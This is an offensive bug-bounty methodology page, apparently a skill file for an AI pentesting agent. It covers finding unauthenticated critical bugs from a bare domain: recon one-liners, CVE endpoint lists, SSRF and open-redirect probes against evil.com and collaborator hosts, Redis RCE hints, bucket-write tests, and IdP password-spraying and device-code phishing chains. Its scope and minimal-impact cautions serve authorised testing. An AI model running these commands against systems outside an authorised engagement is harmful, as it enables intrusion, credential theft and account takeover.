> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

> Field lessons: 19 lesson section(s) from earlier hunts that were copied here are kept once each on `bbp/field_lessons`, and you can search them in the knowledge base.
> Tools: this page names burp, jsluice, linkfinder, gau, waybackurls, amass, which EVA's sandbox doesn't have; `eva/tool_map` says what to use instead.
> Original text of this page, unchanged: `/workspace/eva-skills/original/p1_unauth_recon_agent.md`.

# P1-UNAUTH-RECON-AGENT — Critical Bugs from Just a TLD

> **Scope reminder**: Confirm `target.tld` is in-scope for an active bug-bounty program / pentest engagement / CTF before any active probing. Many findings below are passive-discoverable, but PoCs require authorization.

---

## CORE PHILOSOPHY (read once)

1. **A TLD is more attack surface than you think.** From `target.tld` alone you can usually find 100–10,000 subdomains, 50+ tech stacks, dozens of exposed services, and at least one P1 within hours — if you know where to look.
2. **Unauth bugs are higher-impact by definition.** Every "no auth required" finding multiplies severity (CVSS AV:N/PR:N), and triagers fast-track them.
3. **The four highest-yield buckets, in order:**
   - **Exposure** (something internal facing the internet that shouldn't)
   - **Takeover** (dangling DNS, abandoned cloud resource, expired domain)
   - **Pre-auth CVE** (the asset runs a known-vulnerable version)
   - **Secrets** (credentials/tokens/keys leaked in public code or JS)
4. **Recon is the bug.** ~70% of unauth P1s are found in Phase 1–2 (recon + fingerprint) before you ever send an exploit payload.
5. **Verify before you celebrate.** A naked Jenkins login page is not a P1. A Jenkins with anonymous read on `/script` is. Always click through.
6. **Never exfil real data.** Read enough to prove impact (one record, one config key, one PII field) and stop.

---

## PHASE 0 — INPUT NORMALIZATION

You are given `target.tld` (e.g. `acme.com`). Normalize before working:

```
T=acme.com                       # primary TLD
APEX=$(dig +short $T NS | head -1) # confirm authoritative NS
ORG=$(whois $T | grep -iE 'organi[sz]ation|registrant')
ASN=$(whois -h whois.cymru.com " -v $(dig +short $T)" | tail -1)
```

Decide: is this a **single-product** TLD (one app, one host), a **corporate umbrella** (hundreds of subdomains), or an **infra-only** TLD (CDN/edge only)? The killchain differs.

---

## PHASE 1 — PASSIVE RECON (zero traffic to target)

Read `references/recon-passive.md` for full one-liners. Minimum viable harvest:

```bash
# Subdomains (multi-source, dedupe)
subfinder -d $T -all -silent -o subs.txt
amass enum -passive -d $T -silent >> subs.txt
curl -s "https://crt.sh/?q=%25.$T&output=json" | jq -r '.[].name_value' | tr ',' '\n' >> subs.txt
chaos -d $T -silent >> subs.txt
github-subdomains -d $T -t $GH_TOKEN >> subs.txt
cero $T >> subs.txt                     # cert-SAN-based, finds internal-looking hosts
sort -u subs.txt > subs.uniq

# Historical URLs (great for hidden/old endpoints)
gau --threads 10 $T > urls.gau
waybackurls $T > urls.wb
cat urls.* | grep -E '\.(json|xml|env|bak|swp|sql|zip|tar|gz|7z|log|pem|key)$' > juicy.urls

# Public secrets under the org (high signal)
trufflehog github --org=$ORG --only-verified
gitleaks --repo-search $ORG
noseyparker scan github --org $ORG

# Public NPM/PyPI packages mentioning the org (dependency-confusion seeds)
npm search "@$ORG/" || npm search "$ORG"
pip search "$ORG"
```

**Decision gate — proceed to Phase 2 only when:**
- ≥1 subdomain list with ≥50 hosts (or all of them if the TLD is small)
- Historical URLs collected
- Org GitHub/GitLab presence enumerated

---

## PHASE 2 — ACTIVE FINGERPRINTING

```bash
# Probe alive + tech + IP + CNAME (CNAME is the takeover signal)
httpx -l subs.uniq -silent -status-code -title -tech-detect -ip -cname -cdn -json > probe.json

# Port scan unique IPs (top 1000, then deep on interesting ones)
awk '{print $NF}' probe.json | jq -r '.host' | sort -u > hosts.uniq
naabu -list hosts.uniq -top-ports 1000 -o ports.txt
nmap -sV -sC -p- --min-rate 5000 -iL hosts.uniq -oA nmap.deep

# Screenshot everything (visual triage is fast)
gowitness file -f subs.uniq -P shots/

# JS harvest + endpoint extraction
katana -list subs.uniq -d 5 -jc -kf all -aff -fs fqdn -o crawled.txt
cat crawled.txt | grep -E '\.js(\?|$)' | uniq > js.urls
mkdir -p js && cd js && wget -q -i ../js.urls && cd ..
linkfinder -i 'js/*.js' -o cli > js.endpoints
jsluice urls js/*.js
trufflehog filesystem js/ --only-verified  # secrets in JS

# Source maps (huge — full source disclosure)
grep -rE 'sourceMappingURL=' js/ | awk -F'=' '{print $NF}' > sourcemaps.txt
```

**Decision gate — what to attack first (route to phases 3.X):**
| Signal | Route |
|---|---|
| CNAME points to abandoned cloud provider | **3.1 Subdomain Takeover** |
| `.git/HEAD`, `.env`, `web.config`, `.DS_Store` reachable | **3.2 Source/Config Exposure** |
| Banner = Jenkins/Spring/Grafana/Kibana/ES/Mongo/Redis/Solr/Druid/Airflow/Argo/Consul/Etcd | **3.3 Exposed Services** |
| Title/tech matches known pre-auth CVE | **3.4 Pre-auth CVE** |
| AWS/GCS/Azure bucket reference in JS or HTML | **3.5 Cloud Storage** |
| `?url=`, `?image=`, `?callback=`, `?return_to=` unauth | **3.6 Unauth SSRF / Open Redirect** |
| `Access-Control-Allow-Origin: *` + `Allow-Credentials: true` | **3.7 CORS Misconfig** |
| GraphQL endpoint with introspection on, unauth | **3.8 GraphQL Unauth** |
| Verified secret hit from trufflehog/gitleaks | **3.9 Live Secret** |
| Internal-named NPM/PyPI package in `package.json` of JS bundle | **3.10 Dependency Confusion** |
| Origin IP behind CDN guessable (cert SAN, historic DNS, favicon hash) | **3.11 WAF/Origin Bypass** |

---

## THE TOP-10 UNAUTH P1 BUG CLASSES (canonical taxonomy)

Every finding should map to one of these. CVSS scores are the typical ceiling when impact is fully demonstrated. Manual hunting techniques first — automation (nuclei/sqlmap) is a confirmation aid, never the discovery method.

| # | Bug class | CVSS ceiling | Manual signal to hunt |
|---|---|---|---|
| 1 | **Pre-auth RCE** | 10.0 | Banner/version match for vulnerable product; old endpoints in wayback; debug routes; dev/stage hosts |
| 2 | **SQLi — auth bypass / dump** | 9.8 | Error strings, time-skew on `'`/`"`/`;`, ORDER BY differential, header & cookie reflection in queries |
| 3 | **Unauth SSRF (full internal access)** | 9.8 | Any `url=`/`image=`/`fetch=`/`webhook=`/`callback=` param on unauth path, PDF/image renderer, link preview |
| 4 | **IDOR — mass data exposure** | 9.1 | `/api/.../{id}` sequential IDs, public exports, GUID predictability, `/profile/{slug}`, `/invoice/{n}` |
| 5 | **Auth bypass via JWT / token flaws** | 9.8 | `alg:none`, `kid` traversal/SQLi, weak HS256 secret, public-key confusion, no signature verification |
| 6 | **XXE** | 9.1 | XML POST endpoints, SOAP, SAML, SVG/DOCX/XLSX upload, OOXML, RSS importer |
| 7 | **Path traversal → arbitrary file R/W** | 9.3 | `?file=`, `?path=`, `?download=`, `?template=`, double-encoded `..%2f`, archive extraction |
| 8 | **BOLA on GraphQL/REST (no-auth API)** | 9.1 | Endpoint reachable without cookie/JWT; `node(id:"...")`; verb-tunneling; `/internal/`; mobile API origin |
| 9 | **Unauth RFI / LFI** | 8.8 | `?page=`, `?include=`, `?module=`, PHP wrappers (`php://filter`, `data://`), log poisoning |
| 10 | **Exposed admin panels / default creds** | 8.8 | Title/favicon match, `/admin`, `/manager`, `/jenkins`, `/grafana`, `/console`, vendor default creds |
| 11 | **Credential republished to third parties** | 8.1–9.3 | Any page that takes a secret in a query param AND loads ad/analytics tags — the tag reads `document.location.href` and ships the whole URL to the vendor. See §3.14 |
| 12 | **Anonymous endpoint handing out a live credential** | 5.4–9.1 | `/api-key/docs`, `/demo`, `/sandbox`, `/playground`, `/sample` — measure the *capability* it grants before reporting; by-design demo creds are usually out of scope. See §3.15 |

→ Detailed manual playbooks for each: `references/top10-unauth.md`

---

### 3.14 — Credential republished to third-party analytics (P1 class, 2026-11)

A page that accepts a credential in the **query string** and also embeds marketing tags
will broadcast that credential to every ad vendor on page load. The tags read
`window.location.href` and copy it into their own request; `Referrer-Policy:
strict-origin-when-cross-origin` does **not** stop this (that header only governs the
`Referer` header, not JS reading `document.location`).

**Hunt pattern:** any diagnostic/console/login page with a "prefill from URL" feature
(`?key=`, `?token=`, `?apikey=`, `?keyName=`) on a domain that also runs HubSpot / GA /
LinkedIn Insight / GTM.

**Proof steps (all mandatory):**
1. Capture **every** request the page makes and classify per host **and per location**
   (URL param / body / header). A naive "secret anywhere in the blob" test false-positives
   because your own requested URL is inside the vendor URLs.
2. Run the **negative control**: same secret entered into the **form** instead of the URL.
   Zero leaks on the form path is what makes the report precise rather than a guess.
3. **Weaponise the leak** against the customer's own service: use the leaked secret to
   mint a token, call an authenticated read endpoint, perform an authenticated write.
   "It appeared in a URL" alone is Informational; "it unlocked the whole app" is a P1.

**Scope precision:** the report must state explicitly that the credential is the
**victim's own**, not the vendor's published demo key — many programs exclude
by-design credentials, and the distinction is the whole report.

### 3.15 — Anonymous credential endpoints: measure capability, then dedupe

Public endpoints that return credentials are common. Before writing anything up:
- Fetch **twice** — does it rotate? does the old one still work?
- **Mint a token from it** and read back the **capability actually granted**; then test
  what that capability reaches. `{"*":["*"]}` on a customer-facing app is a finding;
  `{"*":["*"]}` on a vendor-published demo app is usually out of scope.
- Check the program's exclusions for "exposed by design / demo / sandbox" before writing.
  The reportable version of this class is always the **customer's** key, not the vendor's.

### 3.16 — Three techniques that turn "a credential leaked" into a demonstrable impact

**3.16a — The 400 error that enumerates your own capabilities.** Token-mint endpoints
(Realtime-style `POST /keys/{appId}.{keyName}/requestToken` with Basic auth, or any
signed-request API) validate the requested capability against the key's. Request an
operation that does not exist and the error body lists every operation the resource
allows:

```
POST /keys/APP.KEY/requestToken
Authorization: Basic base64("APP.KEY:SECRET")
{"keyName":"APP.KEY","capability":"{\"zzz\":[\"zzz\"]}","ttl":3600000,"timestamp":<ms>}

-> 400 40000 {"error":{"message":"... allowed operations: publish, subscribe,
   history, presence, push-admin, message-update-any, ..."}}
```

That single request tells you the **entire capability surface** of a credential without
guessing operation names, and it tells you which op to weaponise next. It is a read-only
probe — it mints nothing. Use it on every credential you obtain.

**3.16b — Probe the write path with an EMPTY body to prove authorisation without sending
anything.** To show a token holds `push-admin` (or `message-delete-any`, or `publish`) you
do not need to complete the action. Send the call with an **empty or invalid body**: an
authorised-but-invalid request returns a **validation** error (`40000`), while an
unauthorised one returns an **authorisation** error (`40160`). The error code is the
evidence, and **no notification, message or record is ever created**:

```
POST /push/publish            (empty body)
  authorised   -> 400 40000  ("must contain a recipient")     <- capability proven
  unauthorised -> 401 40160  ("not permitted")
```

Never send a real push/email/SMS to someone else's device to prove this. The empty-body
probe is strictly better and is safe on a shared demo app.

**3.16c — The credential-in-URL class has a mitigation you must look for: a server-side
302 that strips the query string.** Not every route that takes a credential in the URL
leaks it. A correct implementation answers the token-bearing URL with a **302** whose
`Location` has no query string, so the page renders on a token-free URL and the tag
bundle fires there. So:

1. Map every credential-in-URL route (`/reset?token=`, `/unlock?token=`,
   `/invite/{token}`, `/verify?code=`, `/magic-link?token=`, `/sso?SAMLRequest=`).
2. Fetch each **without following redirects** and record the status + `Location`.
   A `200` at the token URL is the risk; a `302` to a token-free URL is the mitigation.
3. Diff the routes against each other. **The route that lacks the 302 is the bypass**, and
   it is a much stronger finding than "tokens leak to analytics" because it names a
   specific, fixable inconsistency.
4. **Run the negative control with a LIVE credential.** A dummy token can take a different
   code path from a real one. If the negative control is what your report rests on, the
   control must be a real, redeemable credential — and if obtaining one would require
   lockout probing or brute force, that is out of scope: report the parameter disclosure
   and state the bound honestly instead of forcing the impact.

**How to tell which app serves a route (one line, always useful):** a Rails/Erb page
emits **no** `<meta property="og:url">` and **no** `<link rel="canonical">`; the SPA
shell emits both. Routes without them are served by a *different* application with its own
mitigations — which is exactly where the un-fixed sibling route usually lives.

### 3.17 — The header IS the identity: a client-supplied identity field the server never binds to a session

**Class:** missing authorization / broken authentication (CWE-306 / CWE-862 / CWE-639). This is the
single most under-reported P1-class shape in mobile-API bug bounty, because the app itself sends the
same request — so it looks like "working as designed" until you diff it against the server's checks.

**Signature.** Any endpoint that (a) takes a subject/owner/account identifier from a **header, query
or body field the client fully controls** (commonly `username`, `userId`, `customerId`, `accountId`,
`memberId`, `sub`, `x-user-*`, `new-customer-id`), and (b) is reachable **without** a session, token
or other credential, and (c) performs **only an existence check** on that value.

**The test — three requests, one header apart:**

```
1. with the header set to the victim's id  ->  200 + data/challenge bound to the victim
2. with the header REMOVED                 ->  401 (proves the header is the ONLY identity input)
3. with the header set to a non-existent id ->  401 with a DIFFERENT message
                                              (proves an existence oracle)
```

If (1) returns data about the victim and (2) returns 401, the server never consulted a credential.
Adding a **genuine session** for a different principal and replaying (1) is the fourth probe — if the
result is byte-identical, the session is *irrelevant*, which is the proof you want for the report.

**Then prove the STATE change, not just the 200.** A `200` alone is "technically possible" and gets
downgraded (triage rule Q6). Find the state the request creates and show it from the victim's side:
replay the *victim's own legitimate* identical request afterwards and show it is now refused
(`409`/`ERR_*_ALREADY_EXISTS`/"already registered"). That turns "I got a 200" into "I wrote state
owned by another principal", which is a real integrity impact.

**Strengthen with the shipped app's own header set.** If the app sends a distinctive header combo
(a `forgot-passcode: true`, an `x-ciam-rebinding: true`, an `Accept-API-Version: resource=2.0`),
replay the *exact* set. "The exact header set the production app uses is reachable with no credential"
is a much harder report to close than "a custom header combination works".

**The two traps that cost real time:**
- **One-shot state produces false negatives.** If the victim's resource is one-shot per identity, an
  earlier probe of yours has already consumed the slot and the request now 401s. **Always re-verify a
  "blocked" result with a FRESH account** before believing it.
- **A gateway 403 is not an authentication result.** API gateways run input filters that reject
  malformed header values (a non-numeric id, the literal string `None` from a failed variable
  interpolation) with `403 Access Denied` and an empty/`{"source":"apigw"}` body. That is a *filter*
  rejection, not the origin's auth verdict. Fix your request and re-run before drawing any conclusion.
  **The 403 can also be jar-state dependent** — see §3.18.

**Report it honestly.** The missing-authorization defect is the reportable class; the *consequences*
you can demonstrate (existence oracle, resource denial) are often on the program's non-qualifying list,
so state them as supporting symptoms and say so explicitly. If the obvious next step (completing a
credential-binding handshake you cannot complete from your network) would be full ATO, say **"this step
was not completed and is not claimed"** and describe exactly what blocked it — an overclaimed ATO gets
the whole report closed, including the parts you really did prove.

### 3.18 — Where the identity travels is a separate axis from *what* the identity is (2026-11)

**Class:** methodology refinement of §3.17. Costs a whole session if you miss it.

The client's transport and the server's transport for the same value can be **different places**, and the server
may honour only one of them. Measured on a real ForgeRock AM CIAM: AM reads the customer id from the raw
**`username` HTTP header** — sending the id as a **query parameter** returned `401 "Login failure"` while the
*identical* request with the value moved into the header returned `200` with the victim's id bound into the
response. A tester who copies the client's request shape concludes "the endpoint is closed" and drops a live P1.

> Caution **CORRECTED 2026-11-04.** An earlier revision of this section claimed the shipped client sends the id as a
> **query parameter** (`@Query("username")`). That was wrong: the obfuscated Retrofit annotation the client uses is
> **`@Header`** (`{boolean allowUnsafeNonAsciiValues() default false; String value();}`), so the app sends the id as
> a **header** — the very shape AM honours. The finding is therefore **stronger** than first written: the exploit
> request is byte-identical to the app's own production request, so "the app does it differently" is not available to
> the vendor as a defence. **Never publish a transport claim you have not read from the decompiled source.**

**Always test the value in every plausible carrier:**

```
header      username: <id>        ->  200   (honoured)
query param ?username=<id>        ->  401   (ignored)
body        {"username": "<id>"}  ->  ?
path        /<id>/                 ->  ?
```
and also the *pairings* the client actually uses (e.g. `Accept-API-Version: resource=2.0` + `x-ciam-rebinding`
+ `forgot-passcode` together). Record the matrix in the report: it proves which carrier the server trusts, and
it pre-empts the triager asking "the app sends it this way, how does your request differ?"

**A 2-row carrier matrix is dismissible — run the 4-probe version.** "header → 200, query → 401" leaves the
reviewer thinking the query form failed for an unrelated reason. On two fresh subjects (A = header target,
B = query target):
```
1. header = A                ->  200, A bound in the response
2. query  = B                ->  401
3. query  = A (already used) ->  401 AND NOT the "already exists"/slot error
                                 (the query form never resolved A — it failed at IDENTITY RESOLUTION)
4. header = B                ->  200, B bound  (B untouched by probe 2)
```
Probes 3 and 4 are what make it decisive: the rejected carrier is not read as an identity at all, and the rejected
attempt had **no side effect** on the targeted principal. In the live case, probe 3 answered `401 "Login failure"`
rather than the slot-spent code — proof that the query form never even reached the state check.

**Then establish the CLIENT's carrier and put it in the report.** Identify the obfuscated Retrofit annotation:
`@Header` has member `allowUnsafeNonAsciiValues`, `@Query` has member `encoded()` (mutually exclusive); the
obfuscated `RequestFactory` `instanceof` dispatch order is upstream Retrofit's
`@Url→@Path→@Query→@QueryName→@QueryMap→@Header→@HeaderMap→@Field→@FieldMap→@Part→@PartMap→@Body`; and the
cheapest proof is an interface that uses **both** annotation kinds on the same method, where the query-annotated
values are literally in the path's query string (e.g. `?authIndexType=service&authIndexValue=acr-0`). If the
client's carrier and the server's carrier match, say so in the Impact section — it is the strongest single line in
the report.

**The second trap — the shared cookie jar silently changes the subject.** A single module-level
`requests.Session` reused across probes carries the *previous* principal's session cookie (`iPlanetDirectoryPro`,
`iPlanetDirectoryPro`/`JSESSIONID`, …). The same request can then flip between `200`, `401` and an empty-body
`403` depending only on what ran before it — the reused jar makes the gateway's input filter reject the request.
**One fresh cookie jar per probe.** Only the probe that is deliberately testing "with a genuine session" should
attach one, and it must be attached to a *fresh* jar so the control is unambiguous.

Corollary: **`Accept-API-Version` (and similar version headers) is often NOT the discriminator.** On the same
endpoint the request succeeded with the header, without it, and with `2.0` and `2.1` — what actually changed the
outcome was the jar state. Before blaming a header for a 403/401, re-run the identical request on a fresh jar
and a fresh account, and only then believe a header rule.

**The third trap — a 403 BURST is a rate limiter, not a header requirement.** A gateway-fronted endpoint
typically starts answering `403 Access Denied` after roughly **40 rapid requests** and recovers after a short
pause. Run a fast matrix and the *later* rows all come back `403`; the natural but wrong conclusion is
"row N's extra header is what flipped 403→200". Measured on a live target: a parallel session's burst matrix
"proved" that `Accept-API-Version: resource=2.1` was **required** — its `403`s were the rate limiter firing, and
the paced re-run showed the header-only request (no version header) returning `200` with the victim's id bound
into the response. **The tell is the ORDER:** if the failures cluster late in the matrix and early rows
succeeded, it is a rate limiter, not a header rule.
→ **Pace every request 3-6 s apart and re-run any 403 row alone after a ~60 s wait before believing it.**
Never publish "header X is required" from a burst matrix. Also never publish "the endpoint requires a
version header" as a *mitigation* in the report — a triager will test it and find it false.

**Quick harness for this class** (≈40 probes, one script, no manual curl):

```
for each variant:  fresh jar  +  fresh synthetic account  +  one carrier placement  ->  status + serverData
```
Use reporter-created throwaway accounts (public pre-registration flows make this trivial) so the one-shot slot of
each row is independent and no real account is affected.

**Write the evidence to a per-run, uniquely-named directory.** A second session (another agent, a scheduled
re-run, a leftover background process) working the same target in the same folder **will** truncate or
overwrite flat filenames like `resp1.json` — and it can do so *after* you already cited them in a report
or a chat message. Symptom: the file is 0 bytes, or its mtime is newer than your own write, or
`find -newermt` surfaces files you did not create.
→ Write to `evidence_YYYY-MM-DD/` (or a run-id suffix), have the script emit a machine-readable
`validation.json` with an `all_ok` flag plus a `validation.log` transcript, and **assert every file is
non-empty and self-consistent immediately before attaching it**. In the report, cite the directory path
(`_analysis/evidence_2026-11-04/resp1.json`), never a bare flat filename. When the evidence changes after
delivery, send a **correction message with the new evidence attached** rather than silently editing the
report — and note in the report that a gateway `403` is a rate-limit artefact.

---

### 3.19 — Cloud IdP grant abuse on the customer's own tenant (Entra ID / Keycloak / Okta / Auth0)

**Why this is a P1 class:** a deprecated *direct* grant on one of the target's own app
registrations turns the target's entire identity provider into an unauthenticated password oracle
that skips interactive MFA. It costs $0, needs no account, and is remote.

Discovery order:
1. **Harvest the tenant + client IDs from the target's own hosts.** Every SPA bundle publishes them.
   `grep -o 'msal:{clientId:"[^}]*}'` on an Angular chunk, or read `authority` / `issuer` /
   `clientId` / `clientID` / `scopes` out of any `/api/v1/settings` or
   `/.well-known/openid-configuration`. Also read Argo CD's `/api/v1/settings` — it prints its OIDC
   client id and tenant in clear JSON, unauthenticated.
2. **Run the grant matrix** against the tenant's token endpoint (see the SAAS-IDP VALIDATION
   ADDENDUM in the `triage-validation` skill for the exact AADSTS code table). One request per
   (grant × client × scope). Password grant, client_credentials, device code, refresh token,
   token-exchange, jwt-bearer.
3. **Prove the enumeration oracle with a control pair** (absent account vs a real, publicly known
   service mailbox). Without the positive control the finding gets killed as "no enumeration
   demonstrated".
4. **Measure the absence of throttling** against the non-existent account (never against the real
   one) and report status codes, headers and the latency band.
5. **Probe the device-code flow** — `POST /oauth2/v2.0/devicecode` returning a `user_code` is the
   device-code phishing primitive (RFC 8628 §3.3.1).

Impact chain to argue (and to score separately from what you demonstrated):
username enumeration → password spraying at an unthrottled rate → account takeover of an identity
that also reaches the target's production apps (GitOps control planes, admin portals) →
MFA bypass, because a direct grant performs primary authentication only.

Scope note to put in the report: the token endpoint is vendor-operated, but the **configuration is
the customer's** and the **identifiers come from in-scope customer hosts**. That is what makes it
reportable — and it is why harvesting the identifiers from an in-scope host first is not optional.

Do NOT file this if the only evidence is "the grant might be enabled". The grant must be shown to
be *processed* (an account-lookup error code proves it).

---

## PHASE 3 — UNAUTH P1 KILLCHAINS

### 3.1 — Subdomain Takeover
**Why P1**: Cookie scope, OAuth `redirect_uri`, CORS allowlist, SSO origin, brand abuse.

Read `references/subdomain-takeover.md`. Quick check:
```bash
nuclei -l subs.uniq -t http/takeovers/ -severity high,critical
subzy run --targets subs.uniq --concurrency 50 --hide_fails
# manual: dig CNAME, fetch URL, look for provider-specific 404 fingerprints
```
**Escalation**: claim the dangling resource → host JS / cookies → ATO via cookie injection on sibling subdomain → tenant-wide impact.

### 3.2 — Source Code / Config Exposure
**Why P1**: Full source → secrets → DB creds → RCE chain.
```bash
nuclei -l alive.txt -t http/exposures/ -severity high,critical
# Targeted .git
for u in $(cat alive.txt); do curl -s -o /dev/null -w "%{http_code} $u/.git/HEAD\n" $u/.git/HEAD; done | grep '^200'
# Then full dump
git-dumper http://x.target.com/.git/ ./dumped
# .env / web.config / actuator / Swagger / phpinfo / server-status / .well-known
ffuf -w wordlists/sensitive.txt -u https://FUZZ.$T/FUZZ2 -mc 200,403 -ac
```
**Escalation**: clone repo → trufflehog the history → find DB / cloud creds → pivot.

### 3.3 — Exposed Services (the gold mine)
Read `references/exposed-services.md`. Per-service unauth checks:

```
Jenkins         → /script (Groovy console), /jnlpJars/jenkins-cli.jar, /env-vars.html, /asynchPeople/
                  Pre-auth RCE: CVE-2024-23897 (file read → secret → RCE chain)
Spring Boot     → /actuator/env, /actuator/heapdump (! creds in memory), /actuator/jolokia
Kubernetes API  → /api/v1/namespaces (anonymous), /version, /apis
Etcd            → :2379/v2/keys (cluster secrets)
Consul          → :8500/v1/kv/?recurse
Elasticsearch   → /_cat/indices?v, /_search?q=password
MongoDB         → mongo --host x.target.com (no auth?)
Redis           → redis-cli -h x.target.com (no auth?), then SLAVEOF / CONFIG SET dir for RCE
Memcached       → stats, get *
Grafana         → /api/datasources (auth=anon), CVE-2021-43798 path traversal
Kibana          → /api/console/proxy, /app/kibana#/dev_tools
Airflow         → /admin/airflow/dag_code (DAG source), pre-auth RCE CVE-2022-40127
Argo Workflows  → /api/v1/workflows (anon)
Keycloak (realm) → /realms/<r>/.well-known/openid-configuration, /realms/<r>/account (often public),
                   /realms/<r>/protocol/openid-connect/registrations (is self-service signup open?),
                   POST /realms/<r>/protocol/openid-connect/token with grant_type=password
                   (is ROPC on? is the default public admin-cli client still password-enabled? any lockout?)
Spring Boot spec→ /api-docs, /v3/api-docs, /openapi.json — public OpenAPI contract: names the
                   internal host in servers, the admin routes, and the object types to test for BOLA
Zeppelin        → /#/notebook (no auth) — RCE via Shell interpreter
Drupal          → /core/COMPOSER.json (version), Drupalgeddon variants
GitLab          → /-/users/sign_in (version banner), CVE-2023-7028 (no-click ATO via secondary email)
Confluence      → /login.action?logout=true (version footer), CVE-2022-26134 (OGNL), CVE-2023-22515 (admin creation), CVE-2023-22518 (config wipe)
Atlassian Jira  → /servicedesk/customer/user/login (Jira SD), CVE-2022-0540 / CVE-2023-22501
Citrix ADC      → /vpn/index.html (Citrix Bleed CVE-2023-4966 session hijack)
Fortinet        → /remote/login (FortiOS), CVE-2024-21762, CVE-2022-42475
F5 BIG-IP       → /tmui/login.jsp, CVE-2023-46747, CVE-2022-1388
MOVEit          → /human.aspx → CVE-2023-34362
PaperCut        → CVE-2023-27350 pre-auth RCE
Telerik         → /Telerik.Web.UI.WebResource.axd?type=rau — CVE-2019-18935
Apache Struts   → /struts2-showcase/ → CVE-2017-5638
GhostScript     → upload-based, parser confusion
Apache OFBiz    → CVE-2023-49070 / CVE-2023-51467 (auth bypass + XML-RPC RCE)
```

### 3.4 — Pre-auth CVE Catalog
Read `references/preauth-cves.md` for the comprehensive list. Workflow:
```bash
# Mass fingerprint then map to nuclei templates
nuclei -l alive.txt -severity critical,high -t cves/ -t exposed-panels/ -t default-logins/ -rl 100
# For each hit, MANUALLY confirm version + try public PoC against your own clone first, never blind on prod
```

### 3.5 — Cloud Storage Exposure
Read `references/cloud-storage.md`.
```bash
# Bucket name candidates
for kw in $T $ORG ${T%.*} prod stage dev backup assets media; do echo $kw; done > bn.txt

# S3
for b in $(cat bn.txt); do
  aws s3 ls s3://$b --no-sign-request 2>/dev/null && echo "PUB: $b"
done
# GCS / Azure variants
gsutil ls -p $b gs://$b 2>/dev/null
curl -s "https://$b.blob.core.windows.net/?comp=list"

# Public-write check (only if explicitly in scope and you can PoC with a marker file)
aws s3 cp poc.txt s3://$b/poc-$(date +%s).txt --no-sign-request
```
**Escalation**: writeable JS bundle → supply-chain XSS on every customer page → ATO at scale.

### 3.6 — Unauth SSRF / Open Redirect
Sources from JS / wayback: `url=`, `image=`, `callback=`, `next=`, `redirect=`, `return_to=`, `dest=`, `link=`, `target=`.
```bash
# SSRF probe with collaborator
qsreplace 'http://OOB.collab/SSRF' < urls.params > probe.urls
httpx -l probe.urls -silent
# Open redirect mass test
echo "$T" | gau | gf redirect | qsreplace 'https://evil.com' | httpx -fr -mc 301,302 -location
```
**Escalation**: SSRF → 169.254.169.254 / metadata.google.internal → IMDS creds → S3/source → pivot to higher P1.
**Open redirect → OAuth `redirect_uri` ATO** when the OAuth client allows wildcard / suffix match.

### 3.7 — CORS w/ Credentials
```bash
# Look for ACAO reflection + ACAC:true
for u in $(cat alive.txt); do
  r=$(curl -s -H "Origin: https://evil.com" -I $u)
  echo "$r" | grep -i 'access-control-allow-origin: https://evil.com' >/dev/null && \
    echo "$r" | grep -i 'access-control-allow-credentials: true' >/dev/null && \
    echo "VULN: $u"
done
```
**Escalation**: read authenticated user data via XHR from attacker page → ATO.

### 3.8 — GraphQL Unauth
```bash
for u in $(cat alive.txt); do
  for p in /graphql /api/graphql /v1/graphql /graphiql; do
    r=$(curl -s -X POST $u$p -H 'Content-Type: application/json' \
      -d '{"query":"{__schema{types{name}}}"}')
    echo "$r" | grep -q '__schema' && echo "INTRO ON: $u$p"
  done
done
```
**Escalation**: introspect → find admin/internal queries → BOLA/IDOR → cross-tenant data.

### 3.9 — Live Secret Hunt
Already done in Phase 1, but escalate verified hits:
- AWS key → `aws sts get-caller-identity` → enumerate via `pacu` / `enumerate-iam`
- GitHub PAT → `curl -H "Authorization: token X" https://api.github.com/user`
- Slack token → check `auth.test`, `team.info`, `users.list`
- Stripe / Sendgrid / Twilio → check key type (test vs live) before reporting
**Never** use creds beyond `whoami`-style identity confirmation unless explicit scope says so.

### 3.10 — Dependency Confusion
Read `references/dependency-confusion.md`.
```bash
# Find internal-looking package names in client JS / package.json leaks
grep -rEoh '"@[a-z0-9-]+/[a-z0-9-]+"' js/ | sort -u > pkgs.scoped
grep -rEoh '"[a-z][a-z0-9-]+":\s*"[\^~]?[0-9]' js/ | awk -F'"' '{print $2}' | sort -u > pkgs.flat
# Check which are NOT on npm (the takeable ones)
for p in $(cat pkgs.scoped pkgs.flat); do
  npm view $p name 2>/dev/null || echo "UNCLAIMED: $p"
done
```
**Escalation only with explicit scope**: publish marker package to a private namespace you control; observe DNS callback from build agent. Never ship malicious code.

### 3.11 — WAF / Origin IP Bypass
```bash
# Cert SAN history (origin often in old certs)
curl -s "https://crt.sh/?q=%25.$T&output=json" | jq -r '.[].name_value' | sort -u
# Favicon hash → Shodan
fav=$(curl -s https://$T/favicon.ico | md5sum)
shodan search "http.favicon.hash:$fav"
# Email headers (Received: from real IP)
# DNS history (SecurityTrails, ViewDNS)
```
**Escalation**: bypass CDN → hit origin directly → bypass WAF rules → re-enable disabled endpoints.

---

### 3.12 — API Contract Abuse (read the target's own docs first)

**Before guessing any request body, fetch the target's published contract.** A host that serves
`/api/doc/schema`, `/openapi.json`, `/swagger.json`, `/api-docs`, `/graphql` hands you: the exact
request bodies, the auth scheme, the **per-operation `security:` block** (a `- {}` entry means
anonymous access is permitted), and the inventory of endpoints you cannot reach yet.

**The 405-vs-403 differential (DRF):** `dispatch()` runs `initial()` — authentication + permission
checks — *before* method dispatch. So `GET` on a POST-only endpoint returning **405** (not 403)
means the permission check **passed** → the POST may well be anonymous. Sweep every POST-only
endpoint with a harmless body: `400` (validation error) = view reached unauthenticated; `403 CSRF
Failed` = session needed; `403 not_authenticated` = protected; `200` = anonymous success.

**Read `components.schemas`** — it documents protected endpoints' request/response models too.
That is the recon for a later authenticated session and it shows triage you understand the surface.

**Over-disclosure is what survives triage.** An intended public feature (looking glass, status
page) is usually N/A; what stands is data a public user does not need — internal next-hops,
originator IDs, private-ASN policy communities, RFC1918/CGNAT/link-local/container-bridge
addresses, and the schemas of auth-protected endpoints on the same host. State the
intended-vs-over-disclosed split explicitly in the report.

**Escalation**: replay any session the anonymous response mints against the protected endpoints;
use error-code differentials (200 = found vs 500 = not found) as a mass-enumeration oracle;
sweep sibling product hostnames on the same domains.

Full playbook: `references/api-contract-abuse.md`

---

## PHASE 4 — IMPACT MAXIMIZATION

For each finding, run the **unauth multiplier checklist**:

```
